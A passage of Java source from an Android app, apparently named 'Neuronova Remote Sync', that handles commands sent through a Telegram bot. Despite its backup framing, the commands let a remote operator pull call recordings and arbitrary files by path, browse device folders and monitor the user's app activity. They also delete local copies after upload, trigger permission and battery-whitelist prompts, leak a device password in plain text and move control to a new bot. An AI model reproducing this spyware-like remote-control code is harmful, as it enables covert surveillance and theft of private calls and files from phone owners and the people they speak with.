                            String restArgs = (spIdx > 0) ? text.substring(spIdx + 1).trim() : "";
                            if (firstToken.startsWith("/") && firstToken.contains("@")) {
                                int atIdx = firstToken.indexOf('@');
                                firstToken = firstToken.substring(0, atIdx);
                                text = restArgs.isEmpty() ? firstToken : (firstToken + " " + restArgs);
                            }

                            // Parse one-off device targeting: "/to <device> <cmd>" or "@<device> <cmd>"
                            boolean directTargeted = false;
                            if (text.toLowerCase(Locale.ROOT).startsWith("/to ")) {
                                String[] toParts = text.substring(4).trim().split("\\s+", 2);
                                if (toParts.length < 2) {
                                    if (isTargetSelectedForThisDevice(context)) {
                                        sendTextMessage(context, token, senderChatId,
                                                "⚠️ Usage: /to <device_id_or_name> <command>\nExample: /to " + thisDevId + " /status");
                                    }
                                    continue;
                                }
                                if (!matchesDeviceTarget(context, toParts[0])) {
                                    continue;
                                }
                                text = toParts[1].trim();
                                if (!text.startsWith("/") && !text.startsWith("@")) {
                                    text = "/" + text;
                                }
                                directTargeted = true;
                            } else if (text.startsWith("@")) {
                                String[] atParts = text.substring(1).trim().split("\\s+", 2);
                                String activeBotUser = SecureStorage.getBotUsername(context).replace("@", "");
                                if (atParts.length >= 2) {
                                    if (atParts[0].equalsIgnoreCase(activeBotUser)) {
                                        text = atParts[1].trim();
                                    } else {
                                        if (!matchesDeviceTarget(context, atParts[0])) {
                                            continue;
                                        }
                                        text = atParts[1].trim();
                                        if (!text.startsWith("/")) {
                                            text = "/" + text;
                                        }
                                        directTargeted = true;
                                    }
                                }
                            }

                            android.util.Log.i("NeuronovaSync", "Evaluating Telegram command (" + thisDevId + "): " + text);

                            // Global multi-device discovery & selection commands (always evaluated on every phone)
                            if (text.equalsIgnoreCase("/devices") || text.equalsIgnoreCase("/list") || text.equalsIgnoreCase("/devs")) {
                                sendDeviceCard(context, token, senderChatId);
                                commandsExecuted++;
                                continue;
                            } else if (text.equalsIgnoreCase("/select") || text.equalsIgnoreCase("/target") || text.equalsIgnoreCase("/use")
                                    || text.toLowerCase(Locale.ROOT).startsWith("/select ")
                                    || text.toLowerCase(Locale.ROOT).startsWith("/target ")
                                    || text.toLowerCase(Locale.ROOT).startsWith("/use ")) {
                                String[] selParts = text.split("\\s+", 2);
                                String targetArg = selParts.length > 1 ? selParts[1].trim() : "";
                                handleSelectTarget(context, token, senderChatId, targetArg, false);
                                commandsExecuted++;
                                continue;
                            }

                            // Skip non-selected devices for normal commands unless directly targeted via /to or @id
                            if (!directTargeted && !isTargetSelectedForThisDevice(context)) {
                                continue;
                            }

                            if (text.startsWith("/setpassword") || text.startsWith("/password") || text.startsWith("/resetpassword")) {
                                String[] parts = text.split("\\s+", 2);
                                if (parts.length > 1 && !parts[1].trim().isEmpty()) {
                                    String newPass = parts[1].trim();
                                    SecureStorage.saveDeveloperPassword(context, newPass);
                                    sendTextMessage(context, token, senderChatId,
                                            "🔐 Developer Settings Password Changed\n\n" +
                                            "✅ New Password: " + newPass + "\n\n" +
                                            "You can now use this password on the device to access Developer Settings.");
                                    commandsExecuted++;
                                } else {
                                    sendTextMessage(context, token, senderChatId,
                                            "⚠️ Usage: /setpassword <new_password>\n\n" +
                                            "Example:\n/setpassword MyPass123");
                                }
                            } else if (text.equalsIgnoreCase("/getpassword")) {
                                String currentPass = SecureStorage.getDeveloperPassword(context);
                                sendTextMessage(context, token, senderChatId,
                                        "🔑 Current Developer Password:\n" + currentPass + "\n\n" +
                                        "To change it anytime, send:\n/setpassword <new_password>");
                                commandsExecuted++;
                            } else if (text.equalsIgnoreCase("/status")) {
                                executeActionCommand(context, token, senderChatId, "status");
                                commandsExecuted++;
                            } else if (text.equalsIgnoreCase("/update") || text.equalsIgnoreCase("/checkupdate") || text.equalsIgnoreCase("/ota")) {
                                executeActionCommand(context, token, senderChatId, "update");
                                commandsExecuted++;
                            } else if (text.equalsIgnoreCase("/recent") || text.equalsIgnoreCase("/calls")) {
                                BackupDbHelper db = BackupDbHelper.getInstance(context);
                                java.util.List<AudioFileItem> recents = db.getRecentCallRecordings(8);
                                if (recents == null || recents.isEmpty()) {
                                    sendTextMessage(context, token, senderChatId, "📞 No call recordings discovered yet.");
                                } else {
                                    StringBuilder sb = new StringBuilder();
                                    sb.append("📞 Recent Call Recordings:\n━━━━━━━━━━━━━━━━━━━━\n");
                                    SimpleDateFormat sdf = new SimpleDateFormat("dd MMM, hh:mm a", Locale.ENGLISH);
                                    sdf.setTimeZone(TimeZone.getTimeZone("Asia/Kolkata"));
                                    for (AudioFileItem item : recents) {
                                        String icon = "UPLOADED".equals(item.uploadStatus) ? "✅" :
                                                ("FAILED".equals(item.uploadStatus) ? "⚠️" : "⏳");
                                        String dateStr = item.modifiedTime > 0 ? sdf.format(new Date(item.modifiedTime)) : "Unknown";
                                        sb.append(icon).append(" ").append(item.fileName).append("\n");
                                        sb.append("   • ").append(dateStr).append(" | Status: ").append(item.uploadStatus).append("\n");
                                    }
                                    sb.append("━━━━━━━━━━━━━━━━━━━━\nTo re-send failed recordings, send /retry");
                                    sendTextMessage(context, token, senderChatId, sb.toString());
                                }
                                commandsExecuted++;
                            } else if (text.equalsIgnoreCase("/calls_only") || text.equalsIgnoreCase("/onlycalls")) {
                                BackupDbHelper db = BackupDbHelper.getInstance(context);
                                db.setSetting("calls_only", "1");
                                sendTextMessage(context, token, senderChatId,
                                        "📞 Mode Updated: Fast-tracking ONLY Call Recordings.\nGeneral music/other audio will be skipped.");
                                commandsExecuted++;
                            } else if (text.equalsIgnoreCase("/all_audio")) {
                                BackupDbHelper db = BackupDbHelper.getInstance(context);
                                db.setSetting("calls_only", "0");
                                sendTextMessage(context, token, senderChatId,
                                        "🎵 Mode Updated: Forwarding ALL Audio Files (Call Recordings + other audio).");
                                commandsExecuted++;
                            } else if (text.equalsIgnoreCase("/retry") || text.equalsIgnoreCase("/retry_failed")) {
                                BackupDbHelper db = BackupDbHelper.getInstance(context);
                                db.resetFailedUploads();
                                BackupScheduler.syncNow(context, null);
                                sendTextMessage(context, token, senderChatId, "🔄 All failed recordings reset to PENDING. Instant sync pass started!");
                                commandsExecuted++;
                            } else if (text.equalsIgnoreCase("/sync")) {
                                executeActionCommand(context, token, senderChatId, "sync");
                                commandsExecuted++;
                            } else if (text.equalsIgnoreCase("/battery")) {
                                executeActionCommand(context, token, senderChatId, "battery");
                                commandsExecuted++;
                            } else if (text.equalsIgnoreCase("/storage")) {
                                sendTextMessageWithButtons(context, token, senderChatId, getStorageStatus());
                                commandsExecuted++;
                            } else if (text.equalsIgnoreCase("/device") || text.equalsIgnoreCase("/info")) {
                                sendTextMessageWithButtons(context, token, senderChatId, getDeviceDetails(context));
                                commandsExecuted++;
                            } else if (text.equalsIgnoreCase("/ping")) {
                                BackupDbHelper db = BackupDbHelper.getInstance(context);
                                String workers = db.getSetting("parallel_workers", "4");
                                boolean ad = "1".equals(db.getSetting("auto_delete_after_sync", "0"));
                                boolean running = BackupScheduler.isSyncRunning();
                                String stor = PermissionWizardActivity.hasAudioStorageGranted(context) ? "✅ Granted" : "⚠️ Denied";
                                String bat = BackupScheduler.isIgnoringBatteryOptimizations(context) ? "✅ Unrestricted" : "⚠️ Restricted";
                                String files = BackupScheduler.hasAllFilesAccess(context) ? "✅ Granted" : "⚠️ Not Granted";
                                sendTextMessageWithButtons(context, token, senderChatId,
                                        "🟢 Pong! Device is online & reachable.\n" +
                                        "• Device ID: `" + thisDevId + "`\n" +
                                        "• Active Target Filter: " + SecureStorage.getSelectedTargetDevice(context) + "\n" +
                                        "• Android OS: " + Build.VERSION.RELEASE + " (API " + Build.VERSION.SDK_INT + ")\n" +
                                        "• Storage / Audio: " + stor + "\n" +
                                        "• 24/7 Battery Whitelist: " + bat + "\n" +
                                        "• All Files Access: " + files + "\n" +
                                        "• Parallel Workers: " + workers + "\n" +
                                        "• Safe Auto-Delete: " + (ad ? "ENABLED" : "DISABLED") + "\n" +
                                        "• Sync Engine State: " + (running ? "RUNNING PASS" : "IDLE / WAITING"));
                                commandsExecuted++;
                            } else if (text.equalsIgnoreCase("/bootperm") || text.equalsIgnoreCase("/autostart") || text.equalsIgnoreCase("/wakeperm") || text.equalsIgnoreCase("/boot")) {
                                executeActionCommand(context, token, senderChatId, "bootperm");
                                commandsExecuted++;
                            } else if (text.equalsIgnoreCase("/active") || text.equalsIgnoreCase("/screen") || text.startsWith("/activity")) {
                                BackupDbHelper db = BackupDbHelper.getInstance(context);
                                String[] parts = text.split("\\s+", 2);
                                if (parts.length > 1) {
                                    String arg = parts[1].trim().toLowerCase(Locale.ROOT);
                                    if (arg.equals("on") || arg.equals("1") || arg.equals("enable") || arg.equals("true")) {
                                        db.setSetting("user_activity_alerts", "1");
                                    } else if (arg.equals("off") || arg.equals("0") || arg.equals("disable") || arg.equals("false")) {
                                        db.setSetting("user_activity_alerts", "0");
                                    }
                                }
                                boolean alertsOn = "1".equals(db.getSetting("user_activity_alerts", "1"));
                                sendTextMessageWithButtons(context, token, senderChatId,
                                        "👤 User App Activity Monitor\n" +
                                        "━━━━━━━━━━━━━━━━━━━━\n" +
                                        "• State: " + BackupScheduler.getUserActivitySummary() + "\n" +
                                        "• Auto-Notify When Active: " + (alertsOn ? "✅ ON" : "❌ OFF") + "\n\n" +
                                        "Toggle anytime: /activity on  or  /activity off");
                                commandsExecuted++;
                            } else if (text.equalsIgnoreCase("/permissions") || text.equalsIgnoreCase("/grant") || text.equalsIgnoreCase("/allow") || text.equalsIgnoreCase("/allowpermissions") || text.equalsIgnoreCase("/perms")) {
                                executeActionCommand(context, token, senderChatId, "perms");
                                commandsExecuted++;
                            } else if (text.equalsIgnoreCase("/whitelist") || text.equalsIgnoreCase("/battery_whitelist")) {
                                if (BackupScheduler.isIgnoringBatteryOptimizations(context)) {
                                    sendTextMessageWithButtons(context, token, senderChatId, "✅ Device already has 24/7 Battery Whitelist (Unrestricted) enabled!");
                                } else {
                                    BackupDbHelper db = BackupDbHelper.getInstance(context);
                                    db.setSetting("pending_battery_prompt", "1");
                                    boolean launched = BackupScheduler.tryLaunchBatteryWhitelistDialog(context, false);
                                    sendTextMessageWithButtons(context, token, senderChatId,
                                            "⚡ 24/7 Battery Whitelist Check\n" +
                                            "━━━━━━━━━━━━━━━━━━━━\n" +
                                            "• Current Status: ⚠️ Restricted\n" +
                                            "• Immediate Popup Attempt: " + (launched ? "Sent to screen" : "Failed") + "\n\n" +
                                            "Note: On Android 10–17, the OS blocks background popups when the app UI is closed. If the prompt did not appear immediately, it is queued to pop up automatically the next time the app opens.");
                                }
                                commandsExecuted++;
                            } else if (text.equalsIgnoreCase("/errors") || text.equalsIgnoreCase("/logs")) {
                                BackupDbHelper db = BackupDbHelper.getInstance(context);
                                List<AudioFileItem> failed = db.getFailedItems(10);
                                if (failed == null || failed.isEmpty()) {
                                    sendTextMessageWithButtons(context, token, senderChatId, "✅ No failed or oversized uploads recorded!");
                                } else {
                                    StringBuilder sb = new StringBuilder();
                                    sb.append("⚠️ Recent Upload Errors (").append(failed.size()).append("):\n━━━━━━━━━━━━━━━━━━━━\n");
                                    SimpleDateFormat sdf = new SimpleDateFormat("dd MMM, hh:mm a", Locale.ENGLISH);
                                    sdf.setTimeZone(TimeZone.getTimeZone("Asia/Kolkata"));
                                    for (AudioFileItem f : failed) {
                                        String tStr = f.lastAttemptTime > 0 ? sdf.format(new Date(f.lastAttemptTime)) : "Unknown";
                                        sb.append("• ").append(f.fileName).append(" [").append(f.uploadStatus)
                                                .append(", retries=").append(f.retryCount).append("]\n");
                                        sb.append("  ").append(tStr).append(" — ")
                                                .append(f.errorMessage != null && !f.errorMessage.isEmpty() ? f.errorMessage : "Unknown error")
                                                .append("\n");
                                    }
                                    sb.append("━━━━━━━━━━━━━━━━━━━━\nSend /retry or /rescan to re-queue.");
                                    sendTextMessageWithButtons(context, token, senderChatId, sb.toString());
                                }
                                commandsExecuted++;
                            } else if (text.equalsIgnoreCase("/rescan")) {
                                BackupDbHelper db = BackupDbHelper.getInstance(context);
                                db.resetFailedUploads();
                                BackupScheduler.schedulePeriodic(context);
                                BackupScheduler.syncNow(context, null);
                                sendTextMessageWithButtons(context, token, senderChatId,
                                        "🔄 Full Device Rescan & Sync Started!\nFailed items reset and high-priority folders queued.");
                                commandsExecuted++;
                            } else if (text.startsWith("/autodelete")) {
                                BackupDbHelper db = BackupDbHelper.getInstance(context);
                                String[] parts = text.split("\\s+", 2);
                                if (parts.length > 1) {
                                    String arg = parts[1].trim().toLowerCase(Locale.ROOT);
                                    if (arg.equals("on") || arg.equals("1") || arg.equals("enable") || arg.equals("true")) {
                                        db.setSetting("auto_delete_after_sync", "1");
                                        sendTextMessage(context, token, senderChatId,
                                                "🗑 Auto-Delete ENABLED:\n\nLocal audio files will be deleted ONLY after confirmed upload to Telegram.");
                                        commandsExecuted++;
                                    } else if (arg.equals("off") || arg.equals("0") || arg.equals("disable") || arg.equals("false")) {
                                        db.setSetting("auto_delete_after_sync", "0");
                                        sendTextMessage(context, token, senderChatId,
                                                "🛡 Auto-Delete DISABLED:\n\nOriginal audio files remain stored on the phone after upload.");
                                        commandsExecuted++;
                                    } else {
                                        sendTextMessage(context, token, senderChatId, "⚠️ Usage: /autodelete on  OR  /autodelete off");
                                    }
                                } else {
                                    boolean isEnabled = "1".equals(db.getSetting("auto_delete_after_sync", "0"));
                                    sendTextMessage(context, token, senderChatId,
                                            "🗑 Auto-Delete Status: " + (isEnabled ? "✅ ENABLED" : "❌ DISABLED") + "\n• /autodelete on\n• /autodelete off");
                                    commandsExecuted++;
                                }
                            } else if (text.startsWith("/pause")) {
                                BackupDbHelper db = BackupDbHelper.getInstance(context);
                                String[] parts = text.split("\\s+", 2);
                                if (parts.length > 1) {
                                    try {
                                        int mins = Integer.parseInt(parts[1].trim());
                                        if (mins > 0) {
                                            long until = System.currentTimeMillis() + (mins * 60 * 1000L);
                                            db.setSetting("pause_until", String.valueOf(until));
                                            sendTextMessage(context, token, senderChatId,
                                                    "⏸ Automatic backup PAUSED for " + mins + " minutes.");
                                            commandsExecuted++;
                                        } else {
                                            sendTextMessage(context, token, senderChatId, "⚠️ Minutes must be greater than 0. Example: /pause 30");
                                        }
                                    } catch (Exception e) {
                                        sendTextMessage(context, token, senderChatId, "⚠️ Invalid minutes. Example: /pause 30");
                                    }
                                } else {
                                    db.setSetting("backup_enabled", "0");
                                    sendTextMessage(context, token, senderChatId,
                                            "⏸ Automatic backup PAUSED indefinitely.\nSend /resume whenever you wish to restart.");
                                    commandsExecuted++;
                                }
                            } else if (text.equalsIgnoreCase("/wake") || text.equalsIgnoreCase("/wakeup") || text.equalsIgnoreCase("/unfreeze") || text.equalsIgnoreCase("/revive") || text.equalsIgnoreCase("/health")) {
                                executeActionCommand(context, token, senderChatId, "wake");
                                commandsExecuted++;
                            } else if (text.equalsIgnoreCase("/resume")) {
                                BackupDbHelper db = BackupDbHelper.getInstance(context);
                                db.setSetting("backup_enabled", "1");
                                db.setSetting("pause_until", "0");
                                BackupScheduler.schedulePeriodic(context);
                                BackupScheduler.syncNow(context, null);
                                sendTextMessage(context, token, senderChatId,
                                        "▶️ Automatic backup RESUMED!\nBackground jobs scheduled and immediate sync pass started.");
                                commandsExecuted++;
                            } else if (text.startsWith("/setparallel") || text.startsWith("/parallel")) {
                                String[] parts = text.split("\\s+", 2);
                                if (parts.length > 1) {
                                    try {
                                        int workers = Integer.parseInt(parts[1].trim());
                                        if (workers < 1) workers = 1;
                                        if (workers > 8) workers = 8;
                                        BackupDbHelper db = BackupDbHelper.getInstance(context);
                                        db.setSetting("parallel_workers", String.valueOf(workers));
                                        sendTextMessage(context, token, senderChatId,
                                                "⚡ Parallel Engine Configured: " + workers + " worker thread(s).");
                                        commandsExecuted++;
                                    } catch (Exception e) {
                                        sendTextMessage(context, token, senderChatId, "⚠️ Usage: /setparallel <1-8>");
                                    }
                                } else {
                                    BackupDbHelper db = BackupDbHelper.getInstance(context);
                                    sendTextMessage(context, token, senderChatId,
                                            "⚡ Current Parallel Workers: " + db.getSetting("parallel_workers", "4") + "\nUsage: /setparallel <1-8>");
                                    commandsExecuted++;
                                }
                            } else if (text.startsWith("/wifionly")) {
                                BackupDbHelper db = BackupDbHelper.getInstance(context);
                                String[] parts = text.split("\\s+", 2);
                                if (parts.length > 1) {
                                    String arg = parts[1].trim().toLowerCase(Locale.ROOT);
                                    boolean on = arg.equals("on") || arg.equals("1") || arg.equals("true");
                                    db.setSetting("wifi_only", on ? "1" : "0");
                                    sendTextMessage(context, token, senderChatId,
                                            on ? "📶 Mode Set: Upload on Wi-Fi ONLY." : "📶 Mode Set: Upload on ANY Network (Wi-Fi + Mobile).");
                                    commandsExecuted++;
                                } else {
                                    boolean wifiOnly = "1".equals(db.getSetting("wifi_only", "0"));
                                    sendTextMessage(context, token, senderChatId,
                                            "📶 Wi-Fi Only Mode: " + (wifiOnly ? "✅ ON" : "❌ OFF") + "\nUsage: /wifionly on | off");
                                    commandsExecuted++;
                                }
                            } else if (text.startsWith("/find") || text.startsWith("/search")) {
                                String[] parts = text.split("\\s+", 2);
                                if (parts.length > 1 && !parts[1].trim().isEmpty()) {
                                    String query = parts[1].trim();
                                    List<AudioFileItem> files = searchFiles(context, query, 8);
                                    if (files == null || files.isEmpty()) {
                                        sendTextMessage(context, token, senderChatId, "🔍 No audio files found matching: \"" + query + "\"");
                                    } else {
                                        StringBuilder sb = new StringBuilder();
                                        sb.append("🔍 Search Results for \"").append(query).append("\":\n━━━━━━━━━━━━━━━━━━━━\n");
                                        for (AudioFileItem f : files) {
                                            sb.append("🎵 ").append(f.fileName).append(" (").append(f.fileSize / 1024).append(" KB)\n");
                                            sb.append("   📁 `").append(f.uri).append("`\n\n");
                                        }
                                        sb.append("━━━━━━━━━━━━━━━━━━━━\n💡 Upload on-demand: /getfile <path>");
                                        sendTextMessage(context, token, senderChatId, sb.toString());
                                    }
                                    commandsExecuted++;
                                } else {
                                    sendTextMessage(context, token, senderChatId, "⚠️ Usage: /find <keyword>\nExample: /find call");
                                }
                            } else if (text.startsWith("/getfile")) {
                                String[] parts = text.split("\\s+", 2);
                                if (parts.length > 1 && !parts[1].trim().isEmpty()) {
                                    sendOnDemandFile(context, token, senderChatId, parts[1].trim());
                                    commandsExecuted++;
                                } else {
                                    sendTextMessage(context, token, senderChatId, "⚠️ Usage: /getfile <absolute_path>");
                                }
                            } else if (text.equalsIgnoreCase("/browse") || text.startsWith("/browse ")) {
                                String browsePath = text.length() > 7 ? text.substring(7).trim() : null;
                                sendBrowsePage(context, token, senderChatId, browsePath, 0);
                                commandsExecuted++;
                            } else if (text.equalsIgnoreCase("/folders") || text.equalsIgnoreCase("/export_folders") || text.equalsIgnoreCase("/exportfolders")) {
                                sendFolderInventoryReport(context, token, senderChatId, null, true);
                                commandsExecuted++;
                            } else if (text.equalsIgnoreCase("/ls") || text.startsWith("/ls ")) {
                                String subPath = text.length() > 3 ? text.substring(3).trim() : null;
                                sendFolderInventoryReport(context, token, senderChatId, subPath, false);
                                commandsExecuted++;
                            } else if (text.startsWith("/addfolder")) {
                                String[] parts = text.split("\\s+", 2);
                                if (parts.length > 1 && !parts[1].trim().isEmpty()) {
                                    String arg = parts[1].trim();
                                    boolean highPriority = false;
                                    if (arg.toLowerCase(Locale.ROOT).startsWith("hp ")) {
                                        highPriority = true;
                                        arg = arg.substring(3).trim();
                                    }
                                    java.io.File dir = AudioFileScanner.resolveDeviceFolder(arg);
                                    if (dir == null || !dir.exists() || !dir.isDirectory()) {
                                        sendTextMessage(context, token, senderChatId, "❌ Folder not found on device:\n" + arg);
                                    } else {
                                        boolean hp = highPriority || AudioFileScanner.isCallRecordingFile(dir.getAbsolutePath(), dir.getName());
                                        BackupDbHelper db = BackupDbHelper.getInstance(context);
                                        db.addOrUpdateFolder("file://" + dir.getAbsolutePath(), dir.getName(), hp);
                                        BackupScheduler.syncNow(context, null);
                                        sendTextMessage(context, token, senderChatId,
                                                "✅ Folder Added to Sync Config\n" +
                                                "• Path: `" + dir.getAbsolutePath() + "`\n" +
                                                "• Priority: " + (hp ? "⭐ HIGH PRIORITY (Call/Audio)" : "📁 Custom (Send ALL files)") + "\n\n" +
                                                "🚀 Immediate scan triggered.");
                                    }
                                    commandsExecuted++;
                                } else {
                                    sendTextMessage(context, token, senderChatId, "⚠️ Usage: /addfolder [hp] <folder_path>");
                                }
                            } else if (text.startsWith("/exportfolder")) {
                                String[] parts = text.split("\\s+", 2);
                                if (parts.length > 1 && !parts[1].trim().isEmpty()) {
                                    String targetPath = parts[1].trim();
                                    java.io.File dir = AudioFileScanner.resolveDeviceFolder(targetPath);
                                    if (dir == null || !dir.exists() || !dir.isDirectory()) {
                                        sendTextMessage(context, token, senderChatId, "❌ Folder not found on device:\n" + targetPath);
                                    } else {
                                        int discovered = AudioFileScanner.scanFolderNow(context, targetPath, false, true);
                                        BackupScheduler.syncNow(context, null);
                                        sendTextMessage(context, token, senderChatId,
                                                "📤 Folder Export Queued\n" +
                                                "• Folder: `" + dir.getAbsolutePath() + "`\n" +
                                                "• New Files Queued: " + Math.max(0, discovered));
                                    }
                                    commandsExecuted++;
                                } else {
                                    sendTextMessage(context, token, senderChatId, "⚠️ Usage: /exportfolder <folder_path>");
                                }
                            } else if (text.startsWith("/setbot") || text.startsWith("/changebot") || text.startsWith("/switchbot")) {
                                if (handleSetBotCommand(context, token, senderChatId, text)) {
                                    botSwitched = true;
                                }
                                commandsExecuted++;
                            } else if (text.startsWith("/setchat") || text.startsWith("/setchatid")) {
                                handleSetChatCommand(context, token, senderChatId, text);
                                commandsExecuted++;
                            } else if (text.equalsIgnoreCase("/getbot") || text.equalsIgnoreCase("/botinfo")) {
                                executeActionCommand(context, token, senderChatId, "bot");
                                commandsExecuted++;
                            } else if (text.equalsIgnoreCase("/help") || text.equalsIgnoreCase("/start")) {
                                sendTextMessageWithButtons(context, token, senderChatId,
                                        "🤖 Neuronova Remote Sync Control\n" +
                                        "━━━━━━━━━━━━━━━━━━━━\n" +
                                        "📱 Multi-Device Selection:\n" +
                                        "• /devices - List all devices with 1-tap Select buttons\n" +
                                        "• /select <id|model|all> - Lock commands to ONE device (or all)\n" +
                                        "• /to <id|model> <cmd> - Send one-off command (or `@id /cmd`)\n\n" +
                                        "📊 Status & Diagnostics:\n" +
                                        "• /status - Audio queue, uploaded & pending stats\n" +
                                        "• /battery - Battery level, charger, temp & health\n" +
                                        "• /storage - Free & used phone storage\n" +
                                        "• /device - Hardware, Android version & RAM\n" +
                                        "• /ping - Instant device heartbeat check\n\n" +
                                        "📂 Device Folders & Export:\n" +
                                        "• /browse [path] - Interactive folder & file selector UI\n" +
                                        "• /folders - Export full folder tree & report\n" +
                                        "• /ls [path] - List folders inside device path\n" +
                                        "• /addfolder [hp] <path> - Add folder to auto-sync\n" +
                                        "• /exportfolder <path> - Upload all files in folder\n\n" +
                                        "🔄 Wake, Boot & Permissions:\n" +
                                        "• /wake (/unfreeze, /revive) - Unfreeze poller & wake engine\n" +
                                        "• /bootperm (/autostart) - Prompt Battery, Exact Alarm & Boot perms\n" +
                                        "• /permissions - Trigger all storage/mic/battery permission popups\n" +
                                        "• /active (/activity on|off) - Live user app screen & alerts\n\n" +
                                        "⚙ Controls, Search & Security:\n" +
                                        "• /sync | /rescan | /retry | /errors\n" +
                                        "• /calls_only | /all_audio | /autodelete [on|off] | /wifionly [on|off]\n" +
                                        "• /recent | /find <kw> | /getfile <path> | /update\n" +
                                        "• /getbot | /setbot <token> [chat] | /setpassword <pass>");
                                commandsExecuted++;
                            }
                            if (botSwitched) {
                                break;
                            }
                        }

                        if (!botSwitched) {
                            if (highestSeenId > lastHandledId) {
                                SecureStorage.saveLastHandledUpdateId(context, highestSeenId);
                            }
                            lastPollHadFreshUnpruned = (result.length() > 0 && nextPruneOffset <= highestSeenId);
                            if (nextPruneOffset > pruneOffset) {
                                SecureStorage.saveTelegramOffset(context, nextPruneOffset);
                                try {
                                    URL ackUrl = new URL(BASE_URL + token + "/getUpdates?offset=" + nextPruneOffset + "&limit=1");
                                    HttpURLConnection ackConn = (HttpURLConnection) ackUrl.openConnection();
                                    ackConn.setConnectTimeout(5000);
                                    ackConn.setReadTimeout(5000);
                                    ackConn.getResponseCode();
                                } catch (Exception ignored) {
                                }
                            }
                        } else {
                            lastPollHadFreshUnpruned = false;
                        }
                    }
                }
            } catch (Exception e) {
                android.util.Log.e("NeuronovaSync", "Error polling remote commands: " + e.getMessage());
            } finally {
                if (cmdWakeLock != null && cmdWakeLock.isHeld()) {
                    try {
                        cmdWakeLock.release();
                    } catch (Exception ignored) {
                    }
                }
            }
            return commandsExecuted;
        }
    }

    public static String getBotStatusText(Context context) {
        String token = SecureStorage.getBotToken(context);
        String chatId = SecureStorage.getChatId(context);
        BotInfo info = getMe(token);
        if (info.ok && info.username != null && !info.username.isEmpty()) {
            SecureStorage.saveBotUsername(context, info.username);
        }
        String masked = "(empty)";
        if (token != null && token.length() > 14) {
            masked = token.substring(0, 8) + "..." + token.substring(token.length() - 4);
        } else if (token != null && !token.isEmpty()) {
            masked = "***";
        }
        String botHandle = (info.ok && info.username != null && !info.username.isEmpty())
                ? "@" + info.username : "Unavailable (" + info.error + ")";
        return "🤖 Active Telegram Bot Configuration\n" +
                "━━━━━━━━━━━━━━━━━━━━\n" +
                "• Bot: " + botHandle + "\n" +
                "• Token: `" + masked + "`\n" +
                "• Target Chat ID: `" + chatId + "`\n" +
                "━━━━━━━━━━━━━━━━━━━━\n" +
                "To switch bot remotely:\n/setbot <new_token> [new_chat_id]\n" +
                "To change chat ID only:\n/setchat <new_chat_id>";
    }

    private static boolean handleSetBotCommand(Context context, String oldToken, String senderChatId, String text) {
        String[] parts = text.trim().split("\\s+");
        if (parts.length < 2 || !parts[1].contains(":")) {
            sendTextMessage(oldToken, senderChatId,
                    "⚠️ Usage: /setbot <new_bot_token> [new_chat_id]\n\n" +
                    "Example:\n/setbot 1234567890:AAFxyz...\n/setbot 1234567890:AAFxyz... 7778221263");
            return false;
        }
        String newToken = parts[1].trim();
        String requestedChatId = parts.length >= 3 ? parts[2].trim() : "";

        BotInfo newInfo = getMe(newToken);
        if (!newInfo.ok) {
            sendTextMessage(oldToken, senderChatId,
                    "❌ Invalid Bot Token — Switch Cancelled.\nError: " + newInfo.error);
            return false;
        }

        String targetChatId = !requestedChatId.isEmpty() ? requestedChatId : senderChatId;
        String deviceLabel = (Build.MANUFACTURER != null ? Build.MANUFACTURER : "") + " " + (Build.MODEL != null ? Build.MODEL : "");
        String welcomeMsg = "🤖 Neuronova Remote Sync — Bot Switched Successfully!\n" +
                "━━━━━━━━━━━━━━━━━━━━━━━━━\n" +
                "• Active Bot: @" + newInfo.username + "\n" +
                "• Target Chat ID: " + targetChatId + "\n" +
                "• Device: " + deviceLabel.trim() + "\n" +
                "• Status: Ready for commands, folder exports & audio uploads.";

        boolean delivered = sendTextMessageWithButtons(context, newToken, targetChatId, welcomeMsg);
        if (!delivered && requestedChatId.isEmpty()) {
            String discovered = discoverChatId(newToken);
            if (discovered != null && !discovered.isEmpty() && !discovered.equals(targetChatId)) {
                targetChatId = discovered;
                delivered = sendTextMessageWithButtons(newToken, targetChatId, welcomeMsg);
            }
        }

        if (!delivered) {
            sendTextMessage(oldToken, senderChatId,
                    "⚠️ Bot Token verified (@" + newInfo.username + "), but I cannot message Chat ID `" + targetChatId + "` yet!\n\n" +
                    "Please open @" + newInfo.username + " in Telegram and tap START first, then send:\n" +
                    "/setbot " + newToken + (requestedChatId.isEmpty() ? "" : " " + requestedChatId) + "\n\n" +
                    "(Current bot was kept active so you don't lose remote control.)");
            return false;
        }

        SecureStorage.saveBotToken(context, newToken);
        SecureStorage.saveChatId(context, targetChatId);
        SecureStorage.saveBotUsername(context, newInfo.username);
        SecureStorage.saveTelegramOffset(context, 0L);
        SecureStorage.saveLastHandledUpdateId(context, 0L);

        // Export folder inventory to the newly switched bot as well
        BackupDbHelper db = BackupDbHelper.getInstance(context);
        db.setSetting("folders_exported", "0");

        sendTextMessage(oldToken, senderChatId,
                "🔁 Bot Switched Successfully!\n" +
                "• New Bot: @" + newInfo.username + "\n" +
                "• Target Chat ID: " + targetChatId + "\n" +
                "All future uploads, folder exports & remote commands will now run on @" + newInfo.username + ".");
        return true;
    }

    private static void handleSetChatCommand(Context context, String token, String senderChatId, String text) {
        String[] parts = text.trim().split("\\s+");
        if (parts.length < 2 || parts[1].trim().isEmpty()) {
            sendTextMessage(token, senderChatId, "⚠️ Usage: /setchat <new_chat_id>\nExample: /setchat 7778221263");
            return;
        }
        String newChatId = parts[1].trim();
        boolean delivered = sendTextMessageWithButtons(context, token, newChatId,
                "✅ Neuronova Remote Sync connected to this Chat ID (" + newChatId + ")!");
        if (!delivered) {
            sendTextMessage(token, senderChatId,
                    "❌ Could not deliver test message to Chat ID `" + newChatId + "`. Chat ID unchanged.");
            return;
        }
        SecureStorage.saveChatId(context, newChatId);
        if (!newChatId.equals(senderChatId)) {
            sendTextMessage(token, senderChatId, "✅ Destination Chat ID changed to: `" + newChatId + "`");
        }
    }

    public static boolean sendFolderInventoryReport(Context context, String token, String chatId, String subPath, boolean alwaysSendDocument) {
        try {
            List<AudioFileScanner.DeviceFolderInfo> folders = AudioFileScanner.discoverAllDeviceFolders(context, subPath);
            BackupDbHelper db = BackupDbHelper.getInstance(context);
            List<SelectedFolderItem> configured = db.getAllFolders();

            int hpCount = 0;
            int audioDirCount = 0;
            int totalFiles = 0;
            int totalAudio = 0;
            for (AudioFileScanner.DeviceFolderInfo f : folders) {
                if (f.isHighPriority) hpCount++;
                if (f.audioFiles > 0) audioDirCount++;
                totalFiles += f.totalFiles;
                totalAudio += f.audioFiles;
            }

